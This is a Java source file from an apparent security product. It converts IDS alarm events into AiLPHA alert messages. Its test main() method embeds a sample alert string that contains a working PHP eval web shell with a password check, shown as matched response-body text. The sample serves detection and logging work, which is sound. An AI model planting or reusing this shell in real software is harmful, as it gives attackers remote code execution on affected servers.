package com.dbappsecurity.aas.module.ailpha.entity;

import com.alibaba.fastjson.JSONObject;
import com.dbappsecurity.aas.module.ailpha.AilphaMessageUtil;
import com.dbappsecurity.aas.module.log.streaming.event.AlarmLogEvent;
import com.fasterxml.jackson.annotation.JsonProperty;
import lombok.Data;
import lombok.EqualsAndHashCode;
import lombok.experimental.Accessors;
import lombok.extern.slf4j.Slf4j;


/**
 * @Classname :  AlarmLogMessage
 * @Description : 对接ailpha告警日志消息
 * @Date :2023/7/11 9:10
 * @Created by   : lion.li
 */
@Data
@Accessors(chain = true)
@EqualsAndHashCode(callSuper = true)
@Slf4j
public class AilphaAlarmLogMessage extends AilphaBaseMessage{
  /**
   * 攻击链
   */
  String killChain = "KC_Others";
  /**
   * 规则名称
   */
  String ruleName;
  /**
   * 规则ID
   * policyId
   */
  String ruleId;
  /**
   * 发生位置
   */
  String deployment;
  /**
   * 数据信息
   */
  String dataMessage;
  /**
   * 攻击报文高亮位移
   */
  @JsonProperty("HLShift")
  String HLShift;
  /**
   * 将 AlarmLogEvent对象里的字段赋值给 AlarmLogMessage
   * @param event alarmLogEvent
   * @return AlarmLogMessage
   */
  public static AilphaAlarmLogMessage build(AlarmLogEvent event){
    //赋值通过注解能直接赋值的字段
    AilphaAlarmLogMessage msg = new AilphaAlarmLogMessage();
    //公共属性赋值
    msg.buildCommon(event,msg);
    //事件id
    msg.setEventId(String.valueOf(event.getAlarmId()));
    //事件名称
    msg.setName(event.getAlarmName());
    //事件级别
    msg.setSeverity(AilphaMessageUtil.buildSeverity(event.getAlarmLevel()));
    //TODO 数据信息 需要后台加
    msg.setDataMessage(AilphaMessageUtil.buildDataMessage(event.getDataTagHitDetailsRaw()));
    //事件消息
    msg.setMessage(AilphaMessageUtil.buildMessage(event));
    //事件数量eventCount
    msg.setEventCount(event.getAuditIdAll().size());
    //原始数据类型
    msg.setLogType("alert");
    //数据类型
    msg.setDataType("ids");
    //规则名
    msg.setRuleName(event.getAlarmName());
    //规则ID
    msg.setRuleId(event.getPolicyId());
    //高亮位移
    msg.setHLShift(AilphaMessageUtil.buildHLShift(event.getMatchText(),msg));
    // 数据子类
    return msg;
  }

  public static void main(String[] args) {
    String str = "{\"regex\":[\"1009000000000010003|~&~|\\u54cd\\u5e94\\u4f53: |~HiGh~|<?php $s=@$_GET[2];if(md5($s.$s)==\\\"e67c2597ecad64bb4cdad6633b04107f\\\")@eval($_REQUEST[$s]); ?>|~HiGh~||E$L|\\u89c4\\u5219ID: 93002117|E$L|\\u89c4\\u5219\\u540d\\u79f0: \\u68c0\\u6d4b\\u5230\\u670d\\u52a1\\u7aefPHP\\u6e90\\u7801\\u6cc4\\u6f0f\"]}";
    JSONObject jsonObject = JSONObject.parseObject(str);
    System.out.println(jsonObject);
  }
}
